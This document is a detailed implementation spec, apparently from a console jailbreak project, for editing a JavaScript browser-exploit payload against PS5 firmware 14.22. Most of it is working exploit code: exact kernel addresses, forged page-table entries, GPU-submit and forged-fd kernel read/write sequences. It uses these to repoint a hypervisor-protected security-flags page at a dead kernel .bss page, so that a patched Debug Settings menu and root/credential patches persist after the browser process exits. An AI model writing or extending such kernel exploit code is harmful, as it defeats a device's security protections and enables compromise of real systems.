# probe714 → donor-frame remap: menu-persistence impl spec (2026-12-18)

Scope: turn plan §A.5 (option a-1) into an exact, verbatim-anchored edit spec for
`galberik-userland/document/en/ps5/src/poc/payload.probe714.js`. The change makes the
Debug-Settings patch survive WebContent exit by pointing `S`'s PTE at a **dead, kernel-owned,
writable `.bss` donor page** instead of a WebContent-owned user page.

All anchors below sit in the **REMAP section** of the state machine (the `remap_read` /
`remap_write` / `walk` / `verify` rounds and `p714RecordLeaf`). **No anchor touches the R17/R18
cred-patch round.** This is read-only: the spec is the deliverable; do **not** edit or fire the probe.

New beacon tag introduced by this spec: **`P714DP`**.

---

## (a) Byte-verified facts and the mandatory runtime zero-check

### a.1 Segment geometry (verified against `14.22/kernel.elf`)

`readelf -l kernel.elf` → three LOAD segments; the two that matter:

```
RO  LOAD  off 0x00cf0000  vaddr 0xffffffff80ef0000  filesz=memsz 0x00da5000  R      -> [80ef0000, 81c95000)
RW  LOAD  off 0x01a95000  vaddr 0xffffffff81c95000  filesz 0x012dcc28         RW
                                                    memsz  0x023dd040                -> file-backed end 0xffffffff82f71c28
                                                                                        .bss end          0xffffffff84072040
```

* **`S = 0xffffffff81c94064` (`sec_flags`) is in the last 4 KiB page of the RO LOAD segment**
  (`[0xffffffff81c94000, 0xffffffff81c95000)`). Verified: that page's ELF bytes are **all zero**
  (file offset `0xcf0000 + (0x81c94000-0x80ef0000) = 0x1a94000`, 0/4096 non-zero), the previous page
  `0xffffffff81c93000` has 139 non-zero bytes (so the zero fill is real), and the four patched
  qwords read `0` in the ELF at page-relative `0x64 / 0x6c / 0x88 / 0xec`. ⇒ the page is
  boot-initialised by the secure loader and **NPT/HV write-protected**; a direct-map write to its
  frame hard-locks the box (probe713). This is *why* we redirect the PTE instead of writing `S`.

### a.2 The donor page `D = 0xffffffff83f20000` is writable and dead (verified)

* **Writable (R2):** `D` is inside the **RW LOAD segment** and above its file-backed end
  (`0xffffffff83f20000 ≥ 0xffffffff82f71c28`), i.e. pure **`.bss`**. `.bss` is the one image segment
  the HV must leave kernel-writable (the kernel writes globals there constantly). It is below the
  `.bss` end `0xffffffff84072040`, so it is a real mapped image page. Verified.
* **Zero at boot (R3 baseline):** being beyond `filesz`, `D` carries **no file content** — it is
  zero-filled at image load by construction. Verified (hypothetical file offset `0x3d20000` ≥ file
  end `0x2d71c28`).
* **Dead (R1/R3):** `D`'s page `[0xffffffff83f20000, 0xffffffff83f21000)` sits **fully inside
  candidate C1** `0xffffffff83f04bb0–0xffffffff83f37bb0` (27 pages of slack below, 22 above), a
  204 KiB `.bss` run (`dq 6600h dup(?)`) that the plan's full IDA token scan shows has **zero
  cross-references of any kind** and is bounded by individually-named scalars
  (`qword_FFFFFFFF83F04BA8`, `dword_FFFFFFFF83F37BB0`). The "no code takes `D`'s address" conclusion
  is **IDA-derived** (the shipped `kernel.elf` is stripped — 0 section headers, no symtab — so it
  cannot be re-confirmed statically here); mark it **[INFERENCE]**. Static analysis cannot exclude
  `D` being the interior of a base-pointer+index array, so the runtime check below is **mandatory**.
* **Never freed (R1):** image `.bss` is wired at `pmap_bootstrap` and never returned to any
  allocator; tearing down WebContent frees only *its* user pages. So after the remap, WebContent may
  die freely.

### a.3 The runtime zero-check (non-optional)

Before repointing `S` at `D`, the probe MUST prove `D` is dead at runtime:

1. **Borrow-read** the whole 4 KiB of `D` through `P714_COPY`'s PTE (no write bit) and require
   **all 4096 bytes == 0**. If any byte is non-zero → **abort the remap** (fall through to
   `restore`), because `D` is live.
2. (Operator-side) having opened the Guide after a game launch means `D` has already survived
   load-bearing console activity; the zero-check reading all-zero at this point is the empirical
   proof that converts the C1 "dead" [INFERENCE] into fact. The zero-check also doubles as the
   14.00-vs-14.22 `.bss`-layout sanity gate **[RUNTIME-LEAK]** (`q.slide`, `q.pteSVal`, `q.pteSAddr`,
   `q.copyPhys`, `q.copyLeafVal`, `q.donorPhys` are all leak-derived at runtime).
3. After the remap and verify, **post-check**: re-read the 4 KiB (now `S`→`D`) and confirm it is
   byte-identical to the staged edited page `q.sPage`; any delta means `D` is being used and the
   remap must be treated as unsafe.

### a.4 PTE bit budget (all derived from the live leak, `[RUNTIME-LEAK]`)

`flags = q.pteSVal & 0xfff0000000000fffn` preserves `S`'s original low 12 bits **and** NX (bit 63).
For the recorded 14.00 leak `origPteS = 0x800000089da34121`, `flags = 0x8000000000000121`
(`P|A|G`, NX; no `U`, no `W`) — this is what the plan's step-4 `donorPhys | 0x121 | NX` means.

| PTE built | value | purpose |
|---|---|---|
| `q.newPteDonorRead`  | `donorPhys \| 0x125 \| NX` | step-2 liveness borrow: `P \| U \| A \| G`, **no W** |
| `q.newPteDonorWrite` | `donorPhys \| 0x167 \| NX` | step-3 fill borrow: `P \| W \| U \| A \| D \| G` |
| `q.newPteS`          | `flags \| donorPhys`       | step-4 repoint of `S`: `donorPhys \| 0x121 \| NX` |

(`0x125 = 0x121 | 0x4` matches the existing `remap_read` borrow `newPteTest = flags | S_phys | 0x4`,
so the read path is already proven at exactly these bits.)

---

## (b) Verbatim-anchored edit spec (p714S / p714Sync style, tag `P714DP`)

Reuse map: the **donor walk** reuses the existing `'walk'` run/done state machine (just a new
`'donor'` branch in `p714RecordLeaf`); the **repoint of `S`** reuses the existing `'remap_write'`
phase unchanged (its leftover `q.sPage → P714_COPY` write lands in `P714_COPY`'s own frame and is
harmless because `S` no longer points there — documented in EDIT 5). Only the **zero-check** and the
**donor fill** need new run/done bodies.

### EDIT 1 — new state vars + donor scratch buffer (`poc_prepare`)

Anchor (verbatim, `poc_prepare`):

```js
  q.newPteTest = 0n; q.newPteS = 0n; q.thrashTries = 0; q.remapRet = []; q.copyPTEValRead = 0n;
```

Insert **immediately after** that line:

```js
  q.donorPage = p714M(0x1000);
  q.donorVA = 0n; q.donorLeafVal = 0n; q.donorPhys = 0n;
  q.newPteDonorRead = 0n; q.newPteDonorWrite = 0n;
  q.donorNonZero = -1; q.donorZeroOk = false; q.donorWriteOk = false; q.donorPristine = -1;
```

### EDIT 2 — kick off the donor walk instead of `remap_write` (`poc_done`, `remap_read` handler)

Anchor (verbatim, inside `if (ph === 'remap_read')`, the transition line):

```js
      q.phase = ok ? 'remap_write' : 'restore';
```

Replace with:

```js
      if (ok) {
        q.donorVA = BigInt.asUintN(64, 0xffffffff83f20000n + q.slide);
        p714StartWalk(q, 'donor', q.donorVA);
        q.phase = 'walk';
      } else q.phase = 'restore';
```

`p714StartWalk` reuses the populated `q.pml4` from the `S` walk; the `'walk'` run/done machinery
walks `D` with no other change. `q.sPage` already holds `S`'s page with the four field edits applied
(unchanged `remap_read` body, `0x64/0x6c/0x88/0xec`).

### EDIT 3 — `'donor'` leaf branch in `p714RecordLeaf`

Anchor (verbatim, end of `p714RecordLeaf`, the `testVA` branch close):

```js
  if (q.walkLabel === 'testVA') {
    q.testLeafVal = entry; q.testLeafAddr = addr; q.testLevel = level;
    q.testAlias = BigInt.asUintN(64, q.dmapBase + phys);
    q.copyPTEAddr = BigInt.asUintN(64, addr + 8n);
    q.dynAddr = q.copyPTEAddr;
    q.walkStep = 'copypte';
    q.phase = 'read_copypte';
    return;
  }
```

Insert a new branch **after** it (handles both a 4 KiB leaf at `pte` and a 2 MiB leaf at `pde`;
`phys` is already level-correct, and `D` is page-aligned so the mask is exact):

```js
  if (q.walkLabel === 'donor') {
    q.donorLeafVal = entry;
    q.donorPhys = BigInt.asUintN(64, phys & 0x000ffffffffff000n);
    const flags = q.pteSVal & 0xfff0000000000fffn;
    q.newPteS          = BigInt.asUintN(64, flags | q.donorPhys);
    q.newPteDonorRead  = BigInt.asUintN(64, q.donorPhys | 0x125n | 0x8000000000000000n);
    q.newPteDonorWrite = BigInt.asUintN(64, q.donorPhys | 0x167n | 0x8000000000000000n);
    q.phase = 'donor_zero';
    return;
  }
```

### EDIT 4 — new run bodies `donor_zero` and `donor_write` (`poc_run`)

Anchor (verbatim, start of the `remap_write` run branch):

```js
    } else if (q.phase === 'remap_write') {
```

Insert the two new branches **immediately before** that `} else if` (so they chain
`remap_read → walk → donor_zero → donor_write → remap_write`):

```js
    } else if (q.phase === 'donor_zero') {
      // step 2: borrow P714_COPY's PTE -> donorPhys read-only, copy D's page out to q.donorPage
      try {
        const cur = read_buffer(q.srcBuf, P714_SZ);
        const np = new Uint8Array(P714_SZ); np.set(cur, 0);
        p714PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p714PushSrc(q, calls, q.srcBuf, 'dz');
      calls.push(p714S(4, [q.sv0, q.pm4W24, 0x1c], 'dzCmdW'));
      calls.push(p714S(3, [q.sv1, P714_CMD, 0x1c], 'dzCmdR'));
      calls.push(p714S(54, [q.gcFd, P714_GC_SUBMIT, q.submitBufW], 'dzSubmit'));
      calls.push(p714S(240, [q.sleep50, 0], 'dzSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteDonorRead)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteDonorRead >> 32n)) >>> 0;
      calls.push(p714S(123, [q.hitFd + 40, lo, hi], 'dzMap'));
      calls.push(p714S(74, [P714_COPY, 0x1000, P714_PROT_R], 'dzMp1'));
      calls.push(p714S(478, [q.xferFd, 0, 0], 'dzXSeek'));
      calls.push(p714S(4, [q.xferFd, P714_COPY, 0x1000], 'dzXW'));
      const olo = Number(BigInt.asUintN(32, q.copyLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.copyLeafVal >> 32n)) >>> 0;
      calls.push(p714S(123, [q.hitFd + 40, olo, ohi], 'dzRest'));
      calls.push(p714S(74, [P714_COPY, 0x1000, P714_PROT_R | P714_PROT_W | P714_PROT_GPU_R | P714_PROT_GPU_W], 'dzMp2'));
      calls.push(p714S(478, [q.xferFd, 0, 0], 'dzYSeek'));
      calls.push(p714S(3, [q.xferFd, q.donorPage, 0x1000], 'dzYRd'));
    } else if (q.phase === 'donor_write') {
      // step 3: borrow P714_COPY's PTE -> donorPhys RW, push edited q.sPage into D, restore PTE
      try {
        const cur = read_buffer(q.srcBuf, P714_SZ);
        const np = new Uint8Array(P714_SZ); np.set(cur, 0);
        p714PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p714PushSrc(q, calls, q.srcBuf, 'dw');
      calls.push(p714S(4, [q.sv0, q.pm4W24, 0x1c], 'dwCmdW'));
      calls.push(p714S(3, [q.sv1, P714_CMD, 0x1c], 'dwCmdR'));
      calls.push(p714S(54, [q.gcFd, P714_GC_SUBMIT, q.submitBufW], 'dwSubmit'));
      calls.push(p714S(240, [q.sleep50, 0], 'dwSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteDonorWrite)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteDonorWrite >> 32n)) >>> 0;
      calls.push(p714S(123, [q.hitFd + 40, lo, hi], 'dwMap'));
      calls.push(p714S(74, [P714_COPY, 0x1000, P714_PROT_R | P714_PROT_W], 'dwMp1'));
      calls.push(p714S(478, [q.xferFd, 0, 0], 'dwS1'));
      calls.push(p714S(4, [q.xferFd, q.sPage, 0x1000], 'dwW1'));
      calls.push(p714S(478, [q.xferFd, 0, 0], 'dwS2'));
      calls.push(p714S(3, [q.xferFd, P714_COPY, 0x1000], 'dwR1'));
      const olo = Number(BigInt.asUintN(32, q.copyLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.copyLeafVal >> 32n)) >>> 0;
      calls.push(p714S(123, [q.hitFd + 40, olo, ohi], 'dwRest'));
      calls.push(p714S(74, [P714_COPY, 0x1000, P714_PROT_R | P714_PROT_W | P714_PROT_GPU_R | P714_PROT_GPU_W], 'dwMp2'));
```

Notes: `donor_zero` is `remap_read`'s body with target `newPteDonorRead` and destination
`q.donorPage` (no edits applied). `donor_write` maps `copyPTE → donorPhys` RW, then uses
`remap_write`'s existing `xferFd` write pair (`q.sPage → xferFd → P714_COPY`, now aliasing `D`),
then restores `P714_COPY`'s own PTE `q.copyLeafVal` — the "RESTORE P714_COPY ... non-negotiable" rule
of §A.5 step 3.

### EDIT 5 — new done handlers `donor_zero` / `donor_write` (`poc_done`, `R >= 20`)

Anchor (verbatim, start of the existing `remap_read` done handler):

```js
    if (ph === 'remap_read') {
```

Insert **immediately before** it:

```js
    if (ph === 'donor_zero') {
      const err = p714ReadErrno(v, q);
      const mapRet = rv('dzMap'), restRet = rv('dzRest'), mp1 = rv('dzMp1'), mp2 = rv('dzMp2'), xw = rv('dzXW'), yr = rv('dzYRd');
      let nz = -1;
      try {
        const b = read_buffer(q.donorPage, 0x1000);
        nz = 0; for (let i = 0; i < 0x1000; i++) { if (b[i] !== 0) nz++; }
      } catch (e) { nz = -1; }
      q.donorNonZero = nz;
      q.donorZeroOk = (yr === 0x1000 && nz === 0);
      q.phase = q.donorZeroOk ? 'donor_write' : 'restore';
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p714Sync('P714DP', `step=zero|donorVA=${h64(q.donorVA)}|donorPhys=${h64(q.donorPhys)}|donorLeaf=${h64(q.donorLeafVal)}|newPteDRead=${h64(q.newPteDonorRead)}|ret=${mapRet},${restRet},${mp1},${mp2},${xw},${yr}|nonzero=${nz}|zeroOk=${q.donorZeroOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'donor_write') {
      const err = p714ReadErrno(v, q);
      const mapRet = rv('dwMap'), restRet = rv('dwRest'), mp1 = rv('dwMp1'), mp2 = rv('dwMp2'), w1 = rv('dwW1'), r1 = rv('dwR1');
      q.donorWriteOk = (mapRet === 0 && w1 === 0x1000 && r1 === 0x1000 && restRet === 0);
      q.phase = q.donorWriteOk ? 'remap_write' : 'restore';
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p714Sync('P714DP', `step=write|donorPhys=${h64(q.donorPhys)}|newPteDWrite=${h64(q.newPteDonorWrite)}|newPteS=${h64(q.newPteS)}|ret=${mapRet},${mp1},${w1},${r1},${restRet},${mp2}|writeOk=${q.donorWriteOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
```

`donor_write` transitions to the **unchanged** `remap_write` phase, which repoints `S` with
`q.newPteS` (now `donorPhys | 0x121 | NX`), runs the existing 32 MiB `/dev/zero` TLB thrash, reads
`S`'s static slots, and (on `match`) advances to `verify`. No edit to the `remap_write` run body or
its `P714RB` done handler is required.

### EDIT 6 — step-6 post-check phase (`donor_post`)

**EDIT 6a — route `verify` into the post-check (`poc_done`, shared `verify`/`restore` handler).**
Anchor (verbatim, the single transition at the end of the `if (ph === 'verify' || ph === 'restore')`
block):

```js
      q.phase = 'cleanup';
      return false;
    }
```

Replace the `q.phase = 'cleanup';` line (only) with:

```js
      q.phase = (ph === 'verify' && q.donorZeroOk && q.verifyOk) ? 'donor_post' : 'cleanup';
```

This diverts only the successful donor path; `restore` and any non-donor path still go straight to
`cleanup`.

**EDIT 6b — `donor_post` run body.** Add another `} else if` branch alongside EDIT 4 (same insertion
point, before the `remap_write` run branch). It is `donor_zero`'s body with tag `dp` reading back
into `q.donorPage` (`S` now aliases `D`, so a borrow-read of `donorPhys` reads exactly what `S`
serves):

```js
    } else if (q.phase === 'donor_post') {
      try {
        const cur = read_buffer(q.srcBuf, P714_SZ);
        const np = new Uint8Array(P714_SZ); np.set(cur, 0);
        p714PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p714PushSrc(q, calls, q.srcBuf, 'dp');
      calls.push(p714S(4, [q.sv0, q.pm4W24, 0x1c], 'dpCmdW'));
      calls.push(p714S(3, [q.sv1, P714_CMD, 0x1c], 'dpCmdR'));
      calls.push(p714S(54, [q.gcFd, P714_GC_SUBMIT, q.submitBufW], 'dpSubmit'));
      calls.push(p714S(240, [q.sleep50, 0], 'dpSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteDonorRead)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteDonorRead >> 32n)) >>> 0;
      calls.push(p714S(123, [q.hitFd + 40, lo, hi], 'dpMap'));
      calls.push(p714S(74, [P714_COPY, 0x1000, P714_PROT_R], 'dpMp1'));
      calls.push(p714S(478, [q.xferFd, 0, 0], 'dpXSeek'));
      calls.push(p714S(4, [q.xferFd, P714_COPY, 0x1000], 'dpXW'));
      const olo = Number(BigInt.asUintN(32, q.copyLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.copyLeafVal >> 32n)) >>> 0;
      calls.push(p714S(123, [q.hitFd + 40, olo, ohi], 'dpRest'));
      calls.push(p714S(74, [P714_COPY, 0x1000, P714_PROT_R | P714_PROT_W | P714_PROT_GPU_R | P714_PROT_GPU_W], 'dpMp2'));
      calls.push(p714S(478, [q.xferFd, 0, 0], 'dpYSeek'));
      calls.push(p714S(3, [q.xferFd, q.donorPage, 0x1000], 'dpYRd'));
```

**EDIT 6c — `donor_post` done handler.** Insert alongside EDIT 5 (before `if (ph === 'remap_read')`):

```js
    if (ph === 'donor_post') {
      const err = p714ReadErrno(v, q);
      const yr = rv('dpYRd');
      let diff = -1;
      try {
        const now = read_buffer(q.donorPage, 0x1000);
        const want = read_buffer(q.sPage, 0x1000);
        diff = 0; for (let i = 0; i < 0x1000; i++) { if (now[i] !== want[i]) diff++; }
      } catch (e) { diff = -1; }
      q.donorPristine = diff;
      q.phase = 'cleanup';
      const h64 = (x) => '0x' + BigInt.asUintN(64, x).toString(16).padStart(16, '0');
      p714Sync('P714DP', `step=post|donorPhys=${h64(q.donorPhys)}|readLen=${yr}|diffBytes=${diff}|pristine=${(yr === 0x1000 && diff === 0) ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
```

Because the whole 4 KiB of `q.sPage` was written into `D`, `pristine=1` requires full byte-equality;
any `diffBytes > 0` means something else is writing `D` (live page) and the result is unsafe.

### What is intentionally **unchanged**

* The `remap_read` body, the `remap_write` body + `P714RB` done, the `verify`/`P714K` logic, the
  forged-fd kernel read/write primitives, the root/cred flow, `tableB` restore, and `cleanup` fd
  close. `remap_write`'s residual `q.sPage → P714_COPY` write is harmless (lands in `P714_COPY`'s own
  frame; `S` no longer references it).
* The **R17/R18 cred-patch round** — untouched by every anchor above.

---

## (c) Beacons a successful run prints, and persistence confirmation

Chain on success: `… P714RA(copyOk=1) → P714W(step=donor…) → P714DP(step=zero) →
P714DP(step=write) → P714RB(match=1) → P714K(readMatch=1) → P714DP(step=post) → P714$`.

| Beacon | Field assertions on success |
|---|---|
| `P714RA` | `copyOk=1` — `S`'s original page was read into `q.sPage`, four edits applied. |
| `P714W step=pte` (label donor) | donor leaf found; `val` has bit0=1; `phase=donor_zero`. |
| `P714DP step=zero` | `nonzero=0`, `zeroOk=1`, `ret=0,0,0,0,4096,0` (`dzMap/dzRest=0`, `dzYRd=0x1000`), `donorPhys` plausible (`< 0x10_0000_0000`), `phase=donor_write`. **Abort tell:** `nonzero>0` ⇒ `phase=restore` (donor is live — do not repoint). |
| `P714DP step=write` | `writeOk=1`, `ret` shows `dwMap=0, dwW1=4096, dwR1=4096, dwRest=0`, `newPteS=donorPhys\|0x121\|NX`, `phase=remap_write`. |
| `P714RB` | `match=1`, `newPteS` == the donor value, `pteSAddr` == leaked `S` PTE addr, `phase=verify`. |
| `P714K` | `readMatch=1`, `verifyOk=1`, `rootFinal=1` — `S`'s static reads now equal `q.flagsNew` (`sec\|=0x14`, `target_id=0x82`, `qa[1]\|=0x03 qa[2]\|=0x01`, `utok\|=0x01`). |
| `P714DP step=post` | `diffBytes=0`, `pristine=1`, `readLen=4096` — `S` (now→`D`) is byte-identical to the staged page; `D` is not being used by anyone. |
| `P714$` | final summary: `verifyOk=1`, `rootFinal=1`, `copyOk=1`. |

### Confirming the menu survives leaving the Guide

1. During the Guide session, the above chain reaches `P714K readMatch=1` and `P714DP step=post
   pristine=1`. `S`'s PTE (`q.pteSAddr`, a kernel page-table page allocated at `pmap_bootstrap`) now
   points at `donorPhys`, a wired kernel `.bss` frame — **not** at any WebContent user page.
2. Close the User's Guide (WebContent exits). Unlike the old `P714_COPY` frame, `donorPhys` is never
   freed by `vmspace_exit`/`vm_object_terminate` (it belongs to the kernel image mapping), so `S`'s
   PTE keeps resolving to a stable, pristine frame.
3. On the console: open **Settings** and confirm the **★ Debug Settings** row is present with
   WebContent no longer running. Positive persistence = the row stays after a game launch / app
   switch (re-materialising nothing in `D`). This is "survives WebContent exit and app launches until
   power-off" (§A.6: reboot is out of reach — the flags page is re-initialised by the secure loader
   each boot).
4. Regression guard: if a later `P714DP step=post` (re-run from a hijacked daemon, M8/M10) ever
   reports `pristine=0`, `D` has become live — revert the remap (restore `S`'s PTE) and move to the
   §A.2 a-2 donor (wire a leaked heap frame via `vm_page.wire_count`).

### Caveats carried from §A.5

* **TLB on other cores** `[INFERENCE]`: the 32 MiB `/dev/zero` thrash flushes only the running core.
  `P714K` passes because the verifying read migrates onto the patched mapping; for a hardened version
  loop the static verify a few dozen times or pin-and-sweep.
* **`q.slide`, `q.pteSVal`, `q.pteSAddr`, `q.copyPhys`, `q.copyLeafVal`, `q.donorPhys`** are all
  `[RUNTIME-LEAK]`; every address above is `base + slide`. The donor VA constant
  `0xffffffff83f20000` and all PTE bit budgets are byte-verified against `14.22/kernel.elf`; the
  "`D` has zero xrefs" deadness is IDA-derived `[INFERENCE]`, converted to empirical by the
  `P714DP step=zero` all-zero gate.
